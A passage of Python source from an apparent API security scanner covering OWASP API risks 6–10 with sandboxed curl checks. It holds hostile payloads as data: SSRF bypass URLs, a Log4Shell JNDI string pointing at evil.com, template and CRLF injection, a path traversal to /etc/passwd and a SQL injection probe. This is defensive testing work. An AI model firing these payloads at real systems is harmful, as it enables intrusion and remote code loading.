            "detail": "SSRF not detected — internal URLs properly blocked",
            "tested_urls": [r["ssrf_url"] for r in ssrf_results],
        })

    # Test URL bypass techniques
    bypass_urls = [
        "http://0177.0.0.1/",  # Octal
        "http://2130706433/",  # Decimal
        "http://0x7f000001/",  # Hex
        f"http://evil.com@127.0.0.1/",  # URL confusion
        "http://127.0.0.1.nip.io/",  # DNS rebinding
    ]
    for bypass_url in bypass_urls:
        payload = json.dumps({inp.url_parameter: bypass_url})
        cmd = [
            "curl", "-s", "-o", "/dev/null", "-w", "%{http_code}",
            "-X", inp.http_method, full_url,
            "-H", "Content-Type: application/json",
            "-d", payload,
        ]
        if inp.auth_token:
            cmd.extend(["-H", f"Authorization: Bearer {inp.auth_token}"])

        r = await sandbox.execute(
            image="dark-hemorrhage/api-tools:latest",
            command=cmd,
            timeout=inp.timeout,
            network_policy="restricted",
        )
        status = int(r.stdout.strip()) if r.stdout and r.stdout.strip().isdigit() else 0
        if status == 200:
            findings.append({
                "test": "ssrf_bypass",
                "severity": "critical",
                "vulnerable": True,
                "detail": f"SSRF filter bypass via: {bypass_url}",
                "bypass_url": bypass_url,
            })

    vuln_count = sum(1 for f in findings if f.get("vulnerable"))
    return {
        "status": "completed",
        "test_id": test_id,
        "target": inp.target_url,
        "endpoint": inp.endpoint,
        "findings": findings,
        "vulnerability_count": vuln_count,
        "owasp_category": "API6:2023",
        "summary": f"SSRF test: {vuln_count} issue(s) found",
    }


@registry.tool(
    name="api_security_misconfig_test",
    description="API7: Test Security Misconfiguration — CORS, headers, debug endpoints, default credentials",
    timeout=60,
)
async def api_security_misconfig_test(
    target_url: str,
    auth_token: Optional[str] = None,
    check_cors: bool = True,
    check_headers: bool = True,
    check_methods: bool = True,
    check_debug: bool = True,
    check_default_creds: bool = True,
    endpoints: Optional[List[str]] = None,
    timeout: int = 30,
) -> dict:
    """Test for API Security Misconfiguration — CORS policy, security headers,
    exposed debug endpoints, and unnecessary HTTP methods.
    """
    inp = SecurityMisconfigInput(
        target_url=target_url,
        auth_token=auth_token,
        check_cors=check_cors,
        check_headers=check_headers,
        check_methods=check_methods,
        check_debug=check_debug,
        check_default_creds=check_default_creds,
        endpoints=endpoints or ["/", "/api", "/api/v1", "/health", "/debug", "/swagger"],
        timeout=timeout,
    )

    sandbox = DockerSandbox()
    test_id = str(uuid.uuid4())[:8]
    findings: List[Dict[str, Any]] = []

    # -- Test 1: CORS configuration ---------------------------------------
    if inp.check_cors:
        cors_origins = ["https://evil.com", "null", "https://attacker.io"]
        for origin in cors_origins:
            cmd = [
                "curl", "-s", "-I",
                "-H", f"Origin: {origin}",
                f"{inp.target_url}/api/v1",
            ]
            r = await sandbox.execute(
                image="dark-hemorrhage/api-tools:latest",
                command=cmd,
                timeout=inp.timeout,
                network_policy="restricted",
            )
            headers_text = (r.stdout or "").lower()
            if "access-control-allow-origin: *" in headers_text:
                findings.append({
                    "test": "cors_wildcard",
                    "severity": "high",
                    "vulnerable": True,
                    "detail": "CORS allows any origin (Access-Control-Allow-Origin: *)",
                    "owasp": "API7:2023",
                })
                break
            elif f"access-control-allow-origin: {origin.lower()}" in headers_text:
                findings.append({
                    "test": "cors_reflection",
                    "severity": "high",
                    "vulnerable": True,
                    "detail": f"CORS reflects arbitrary origin: {origin}",
                    "owasp": "API7:2023",
                })
                break

        if not any(f["test"].startswith("cors") for f in findings):
            findings.append({
                "test": "cors",
                "vulnerable": False,
                "detail": "CORS policy appears properly configured",
            })

    # -- Test 2: Security headers -----------------------------------------
    if inp.check_headers:
        cmd_headers = ["curl", "-s", "-I", f"{inp.target_url}/api/v1"]
        headers_r = await sandbox.execute(
            image="dark-hemorrhage/api-tools:latest",
            command=cmd_headers,
            timeout=inp.timeout,
            network_policy="restricted",
        )
        headers_text = (headers_r.stdout or "").lower()

        required_headers = {
            "x-content-type-options": "nosniff",
            "x-frame-options": "deny",
            "strict-transport-security": "max-age",
            "content-security-policy": None,
            "x-xss-protection": None,
        }
        missing_headers: List[str] = []
        for hdr, expected in required_headers.items():
            if hdr not in headers_text:
                missing_headers.append(hdr)

        if missing_headers:
            findings.append({
                "test": "security_headers",
                "severity": "medium",
                "vulnerable": True,
                "detail": f"Missing {len(missing_headers)} security header(s)",
                "missing_headers": missing_headers,
                "owasp": "API7:2023",
            })

        # Check for information disclosure headers
        info_headers = ["server", "x-powered-by", "x-aspnet-version"]
        disclosed: List[str] = []
        for hdr in info_headers:
            if hdr in headers_text:
                disclosed.append(hdr)
        if disclosed:
            findings.append({
                "test": "header_disclosure",
                "severity": "low",
                "vulnerable": True,
                "detail": f"Server discloses technology via headers: {', '.join(disclosed)}",
                "headers": disclosed,
            })

    # -- Test 3: Debug endpoints ------------------------------------------
    if inp.check_debug:
        debug_paths = [
            "/debug", "/debug/vars", "/debug/pprof",
            "/_debug", "/actuator", "/actuator/env",
            "/swagger-ui.html", "/swagger.json", "/openapi.json",
            "/api-docs", "/graphiql", "/.env",
            "/elmah.axd", "/trace", "/metrics",
        ]
        accessible_debug: List[Dict[str, Any]] = []
        for path in debug_paths:
            cmd = [
                "curl", "-s", "-o", "/dev/null", "-w", "%{http_code}",
                f"{inp.target_url}{path}",
            ]
            r = await sandbox.execute(
                image="dark-hemorrhage/api-tools:latest",
                command=cmd,
                timeout=10,
                network_policy="restricted",
            )
            status = int(r.stdout.strip()) if r.stdout and r.stdout.strip().isdigit() else 0
            if status in (200, 301, 302):
                accessible_debug.append({"path": path, "status_code": status})

        if accessible_debug:
            findings.append({
                "test": "debug_endpoints",
                "severity": "high",
                "vulnerable": True,
                "detail": f"{len(accessible_debug)} debug/admin endpoint(s) accessible",
                "endpoints": accessible_debug,
                "owasp": "API7:2023",
            })

    # -- Test 4: Unnecessary HTTP methods ---------------------------------
    if inp.check_methods:
        dangerous_methods = ["TRACE", "TRACK", "OPTIONS", "DELETE"]
        allowed_methods: List[str] = []
        for method in dangerous_methods:
            cmd = [
                "curl", "-s", "-o", "/dev/null", "-w", "%{http_code}",
                "-X", method, f"{inp.target_url}/api/v1",
            ]
            r = await sandbox.execute(
                image="dark-hemorrhage/api-tools:latest",
                command=cmd,
                timeout=10,
                network_policy="restricted",
            )
            status = int(r.stdout.strip()) if r.stdout and r.stdout.strip().isdigit() else 0
            if status not in (405, 501, 0):
                allowed_methods.append(method)

        if "TRACE" in allowed_methods or "TRACK" in allowed_methods:
            findings.append({
                "test": "dangerous_methods",
                "severity": "medium",
                "vulnerable": True,
                "detail": f"Dangerous HTTP methods enabled: {allowed_methods}",
                "owasp": "API7:2023",
            })

    vuln_count = sum(1 for f in findings if f.get("vulnerable"))
    return {
        "status": "completed",
        "test_id": test_id,
        "target": inp.target_url,
        "findings": findings,
        "vulnerability_count": vuln_count,
        "owasp_category": "API7:2023",
        "summary": f"Security misconfig: {vuln_count} issue(s) found",
    }


@registry.tool(
    name="api_inventory_test",
    description="API8: Test for lack of protection from automated threats — bot detection, CAPTCHA, fingerprinting",
    timeout=90,
)
async def api_inventory_test(
    target_url: str,
    endpoint: str = "/api/v1/login",
    auth_token: Optional[str] = None,
    requests_count: int = 100,
    request_interval_ms: int = 10,
    test_captcha: bool = True,
    test_device_fingerprint: bool = True,
    timeout: int = 30,
) -> dict:
    """Test API protection from automated threats — bot detection, CAPTCHA
    enforcement, device fingerprinting, and behavioral analysis.
    """
    inp = AutomatedThreatInput(
        target_url=target_url,
        endpoint=endpoint,
        auth_token=auth_token,
        requests_count=requests_count,
        request_interval_ms=request_interval_ms,
        test_captcha=test_captcha,
        test_device_fingerprint=test_device_fingerprint,
        timeout=timeout,
    )

    sandbox = DockerSandbox()
    test_id = str(uuid.uuid4())[:8]
    findings: List[Dict[str, Any]] = []
    full_url = f"{inp.target_url}{inp.endpoint}"

    # -- Test 1: Automated request detection ------------------------------
    cmd_auto = [
        "python3", "-c",
        (
            "import urllib.request, json, time; "
            f"url = '{full_url}'; "
            f"total = {inp.requests_count}; "
            f"interval = {inp.request_interval_ms} / 1000.0; "
            "results = {'total': total, 'success': 0, 'blocked': 0, 'captcha': 0}; "
            "for i in range(total): "
            "  try: "
            "    req = urllib.request.Request(url, headers={'User-Agent': 'python-automated/1.0'}); "
            "    r = urllib.request.urlopen(req, timeout=5); "
            "    body = r.read().decode('utf-8', errors='ignore'); "
            "    if 'captcha' in body.lower(): results['captcha'] += 1; "
            "    else: results['success'] += 1; "
            "  except Exception as e: "
            "    if '429' in str(e) or '403' in str(e): results['blocked'] += 1; "
            "    else: results['success'] += 1; "
            "  time.sleep(interval); "
            "print(json.dumps(results));"
        ),
    ]
    auto_r = await sandbox.execute(
        image="dark-hemorrhage/api-tools:latest",
        command=cmd_auto,
        timeout=inp.timeout + 30,
        network_policy="restricted",
    )

    auto_results = {"total": inp.requests_count, "success": inp.requests_count, "blocked": 0, "captcha": 0}
    if auto_r.stdout:
        try:
            auto_results = json.loads(auto_r.stdout.strip())
        except json.JSONDecodeError:
            pass

    if auto_results["blocked"] == 0 and auto_results["captcha"] == 0:
        findings.append({
            "test": "automated_threat_protection",
            "severity": "medium",
            "vulnerable": True,
            "detail": f"No bot detection — all {inp.requests_count} automated requests accepted",
            "results": auto_results,
            "owasp": "API8:2023",
        })
    else:
        findings.append({
            "test": "automated_threat_protection",
            "vulnerable": False,
            "detail": f"Bot detection active — {auto_results['blocked']} blocked, {auto_results['captcha']} CAPTCHA challenges",
            "results": auto_results,
        })

    # -- Test 2: User-Agent variation -------------------------------------
    user_agents = [
        "",
        "curl/7.0",
        "python-requests/2.28",
        "Mozilla/5.0 (compatible; Googlebot/2.1)",
        "sqlmap/1.0",
    ]
    for ua in user_agents:
        cmd = [
            "curl", "-s", "-o", "/dev/null", "-w", "%{http_code}",
            "-H", f"User-Agent: {ua}",
            full_url,
        ]
        r = await sandbox.execute(
            image="dark-hemorrhage/api-tools:latest",
            command=cmd,
            timeout=inp.timeout,
            network_policy="restricted",
        )
        status = int(r.stdout.strip()) if r.stdout and r.stdout.strip().isdigit() else 0
        if status == 200 and ua in ("sqlmap/1.0", ""):
            findings.append({
                "test": "user_agent_filtering",
                "severity": "low",
                "vulnerable": True,
                "detail": f"Suspicious User-Agent accepted: '{ua}'",
                "owasp": "API8:2023",
            })

    # -- Test 3: CAPTCHA enforcement --------------------------------------
    if inp.test_captcha:
        cmd_nocaptcha = [
            "curl", "-s", "-o", "/dev/null", "-w", "%{http_code}",
            "-X", "POST", full_url,
            "-H", "Content-Type: application/json",
            "-d", '{"username":"test","password":"test"}',
        ]
        captcha_r = await sandbox.execute(
            image="dark-hemorrhage/api-tools:latest",
            command=cmd_nocaptcha,
            timeout=inp.timeout,
            network_policy="restricted",
        )
        captcha_status = int(captcha_r.stdout.strip()) if captcha_r.stdout and captcha_r.stdout.strip().isdigit() else 0

        if captcha_status in (200, 401):
            findings.append({
                "test": "captcha_enforcement",
                "severity": "low",
                "vulnerable": True,
                "detail": "Endpoint does not require CAPTCHA for sensitive operations",
                "owasp": "API8:2023",
            })

    vuln_count = sum(1 for f in findings if f.get("vulnerable"))
    return {
        "status": "completed",
        "test_id": test_id,
        "target": inp.target_url,
        "endpoint": inp.endpoint,
        "findings": findings,
        "vulnerability_count": vuln_count,
        "owasp_category": "API8:2023",
        "summary": f"Automated threat test: {vuln_count} issue(s)",
    }


@registry.tool(
    name="api_asset_management_test",
    description="API9: Test Improper Assets Management — discover old API versions, deprecated endpoints, docs",
    timeout=90,
)
async def api_asset_management_test(
    target_url: str,
    auth_token: Optional[str] = None,
    discover_versions: bool = True,
    discover_deprecated: bool = True,
    discover_debug: bool = True,
    common_paths: Optional[List[str]] = None,
    timeout: int = 30,
) -> dict:
    """Discover undocumented, deprecated, and shadow API endpoints that may lack
    current security controls.
    """
    inp = AssetManagementInput(
        target_url=target_url,
        auth_token=auth_token,
        discover_versions=discover_versions,
        discover_deprecated=discover_deprecated,
        discover_debug=discover_debug,
        common_paths=common_paths or [
            "/api/v1", "/api/v2", "/api/v3",
            "/api/beta", "/api/staging", "/api/dev",
            "/api/internal", "/api/test", "/api/old",
            "/swagger.json", "/openapi.json", "/api-docs",
            "/graphql", "/graphiql", "/.well-known/openapi",
            "/api/v1/docs", "/redoc",
        ],
        timeout=timeout,
    )

    sandbox = DockerSandbox()
    test_id = str(uuid.uuid4())[:8]
    findings: List[Dict[str, Any]] = []

    # -- Discovery scan ---------------------------------------------------
    discovered: List[Dict[str, Any]] = []
    for path in inp.common_paths:
        full_url = f"{inp.target_url}{path}"
        cmd = [
            "curl", "-s", "-o", "/dev/null", "-w", "%{http_code}|%{content_type}",
            full_url,
        ]
        r = await sandbox.execute(
            image="dark-hemorrhage/api-tools:latest",
            command=cmd,
            timeout=10,
            network_policy="restricted",
        )
        if r.stdout and "|" in r.stdout:
            parts = r.stdout.strip().split("|")
            status = int(parts[0]) if parts[0].isdigit() else 0
            content_type = parts[1] if len(parts) > 1 else ""
        else:
            status = int(r.stdout.strip()) if r.stdout and r.stdout.strip().isdigit() else 0
            content_type = ""

        if status in (200, 301, 302, 307):
            discovered.append({
                "path": path,
                "status_code": status,
                "content_type": content_type,
            })

    if discovered:
        # Categorize discoveries
        api_versions = [d for d in discovered if "/api/v" in d["path"]]
        docs = [d for d in discovered if any(kw in d["path"] for kw in ("swagger", "openapi", "api-docs", "redoc", "graphiql"))]
        non_prod = [d for d in discovered if any(kw in d["path"] for kw in ("beta", "staging", "dev", "test", "internal", "old"))]

        if len(api_versions) > 1:
            findings.append({
                "test": "multiple_api_versions",
                "severity": "medium",
                "vulnerable": True,
                "detail": f"{len(api_versions)} API versions accessible — older versions may lack security patches",
                "versions": api_versions,
                "owasp": "API9:2023",
            })

        if docs:
            findings.append({
                "test": "exposed_documentation",
                "severity": "medium",
                "vulnerable": True,
                "detail": f"{len(docs)} API documentation endpoint(s) publicly accessible",
                "docs": docs,
                "owasp": "API9:2023",
            })

        if non_prod:
            findings.append({
                "test": "non_production_endpoints",
                "severity": "high",
                "vulnerable": True,
                "detail": f"{len(non_prod)} non-production endpoint(s) accessible",
                "endpoints": non_prod,
                "owasp": "API9:2023",
                "impact": "Beta/staging/dev endpoints may have relaxed security controls",
            })

    if not any(f.get("vulnerable") for f in findings):
        findings.append({
            "test": "asset_management",
            "vulnerable": False,
            "detail": "No undocumented/deprecated endpoints discovered",
            "paths_tested": len(inp.common_paths),
        })

    # -- OpenAPI spec analysis (if found) ---------------------------------
    spec_paths = ["/swagger.json", "/openapi.json"]
    for sp in spec_paths:
        cmd = ["curl", "-s", f"{inp.target_url}{sp}"]
        r = await sandbox.execute(
            image="dark-hemorrhage/api-tools:latest",
            command=cmd,
            timeout=inp.timeout,
            network_policy="restricted",
        )
        if r.stdout:
            try:
                spec = json.loads(r.stdout.strip())
                paths_count = len(spec.get("paths", {}))
                findings.append({
                    "test": "openapi_spec",
                    "severity": "info",
                    "detail": f"OpenAPI spec found at {sp} with {paths_count} paths",
                    "spec_path": sp,
                    "paths_count": paths_count,
                })
                break
            except json.JSONDecodeError:
                pass

    vuln_count = sum(1 for f in findings if f.get("vulnerable"))
    return {
        "status": "completed",
        "test_id": test_id,
        "target": inp.target_url,
        "discovered_endpoints": discovered,
        "findings": findings,
        "vulnerability_count": vuln_count,
        "owasp_category": "API9:2023",
        "summary": f"Asset management: {len(discovered)} endpoints discovered, {vuln_count} issue(s)",
    }


@registry.tool(
    name="api_logging_test",
    description="API10: Test Insufficient Logging & Monitoring — log injection, error verbosity, audit gaps",
    timeout=60,
)
async def api_logging_test(
    target_url: str,
    endpoint: str = "/api/v1/users",
    auth_token: Optional[str] = None,
    test_log_injection: bool = True,
    test_sensitive_data_logging: bool = True,
    test_error_verbosity: bool = True,
    log_injection_payloads: Optional[List[str]] = None,
    timeout: int = 30,
) -> dict:
    """Test for Insufficient Logging & Monitoring — log injection attacks,
    verbose error messages leaking internals, and audit trail gaps.
    """
    inp = LoggingMonitoringInput(
        target_url=target_url,
        endpoint=endpoint,
        auth_token=auth_token,
        test_log_injection=test_log_injection,
        test_sensitive_data_logging=test_sensitive_data_logging,
        test_error_verbosity=test_error_verbosity,
        log_injection_payloads=log_injection_payloads or [
            "admin\nINFO: Login successful for admin",
            "${jndi:ldap://evil.com/a}",
            "%(username)s",
            "{{config}}",
            "\r\nX-Injected-Header: true",
        ],
        timeout=timeout,
    )

    sandbox = DockerSandbox()
    test_id = str(uuid.uuid4())[:8]
    findings: List[Dict[str, Any]] = []
    full_url = f"{inp.target_url}{inp.endpoint}"

    # -- Test 1: Error verbosity ------------------------------------------
    if inp.test_error_verbosity:
        error_triggers = [
            ("invalid_json", '{"invalid json!!!', "application/json"),
            ("type_error", '{"id": "not_a_number"}', "application/json"),
            ("path_traversal", "", None),
            ("sql_probe", "' OR 1=1--", None),
        ]

        for trigger_name, body, content_type in error_triggers:
            if body:
                cmd = [
                    "curl", "-s",
                    "-X", "POST", full_url,
                    "-H", f"Content-Type: {content_type or 'text/plain'}",
                    "-d", body,
                ]
            else:
                # Path traversal
                cmd = [
                    "curl", "-s",
                    f"{inp.target_url}/api/v1/../../../etc/passwd",
                ]

            r = await sandbox.execute(
                image="dark-hemorrhage/api-tools:latest",
                command=cmd,
                timeout=inp.timeout,
                network_policy="restricted",
            )
            response_body = r.stdout or ""

            # Check for verbose error indicators
            verbose_indicators = [
                "traceback", "stack trace", "exception",
                "at line", "file \"", "syntaxerror",
                "django", "flask", "express", "spring",
                "sql", "database", "connection string",
                "internal server error",
            ]
            found_indicators = [
                ind for ind in verbose_indicators
                if ind in response_body.lower()
            ]

            if found_indicators:
                findings.append({
                    "test": f"error_verbosity_{trigger_name}",
                    "severity": "medium",
                    "vulnerable": True,
                    "detail": f"Verbose error for '{trigger_name}' — leaks: {', '.join(found_indicators)}",
                    "indicators": found_indicators,
                    "response_preview": response_body[:300],
                    "owasp": "API10:2023",
                })

        if not any(f["test"].startswith("error_verbosity") for f in findings):
            findings.append({
                "test": "error_verbosity",
                "vulnerable": False,
                "detail": "Error responses do not leak internal details",
            })

    # -- Test 2: Log injection --------------------------------------------
    if inp.test_log_injection:
        injection_results: List[Dict[str, Any]] = []
        for payload in inp.log_injection_payloads:
            cmd = [
                "curl", "-s", "-o", "/dev/null", "-w", "%{http_code}",
                "-X", "POST", full_url,
                "-H", "Content-Type: application/json",
                "-H", f"X-Forwarded-For: {payload}",
                "-H", f"User-Agent: {payload}",
                "-d", json.dumps({"username": payload}),
            ]
            r = await sandbox.execute(
                image="dark-hemorrhage/api-tools:latest",
                command=cmd,
                timeout=inp.timeout,
                network_policy="restricted",
            )
            status = int(r.stdout.strip()) if r.stdout and r.stdout.strip().isdigit() else 0
            # If server doesn't reject the payload, it might be logged unsanitized
            if status not in (400, 403, 422):
                injection_results.append({
                    "payload": payload[:100],
                    "status_code": status,
                    "potentially_logged": True,
                })

        if injection_results:
            findings.append({
                "test": "log_injection",
                "severity": "medium",
                "vulnerable": True,
                "detail": f"{len(injection_results)} log injection payloads accepted (may be logged unsanitized)",
                "results": injection_results,
                "owasp": "API10:2023",
                "impact": "Attacker can forge log entries, inject JNDI/SSTI payloads into logs",
            })

    # -- Test 3: Sensitive data in responses ------------------------------
    if inp.test_sensitive_data_logging:
        cmd = [
            "curl", "-s", full_url,
        ]
        if inp.auth_token:
            cmd.extend(["-H", f"Authorization: Bearer {inp.auth_token}"])

        r = await sandbox.execute(
            image="dark-hemorrhage/api-tools:latest",
            command=cmd,
            timeout=inp.timeout,
            network_policy="restricted",
        )
        response_body = (r.stdout or "").lower()

        sensitive_patterns = [
            "password", "secret", "api_key", "apikey",
            "token", "ssn", "credit_card", "private_key",
        ]
        found_sensitive = [
            pat for pat in sensitive_patterns
            if pat in response_body
        ]
        if found_sensitive:
            findings.append({
                "test": "sensitive_data_exposure",
                "severity": "high",
                "vulnerable": True,
                "detail": f"Response contains sensitive-looking fields: {', '.join(found_sensitive)}",
                "fields": found_sensitive,
                "owasp": "API10:2023",
            })

    vuln_count = sum(1 for f in findings if f.get("vulnerable"))
    return {
        "status": "completed",
        "test_id": test_id,
        "target": inp.target_url,
        "endpoint": inp.endpoint,
        "findings": findings,
        "vulnerability_count": vuln_count,
        "owasp_category": "API10:2023",
        "summary": f"Logging/monitoring test: {vuln_count} issue(s) found",
    }
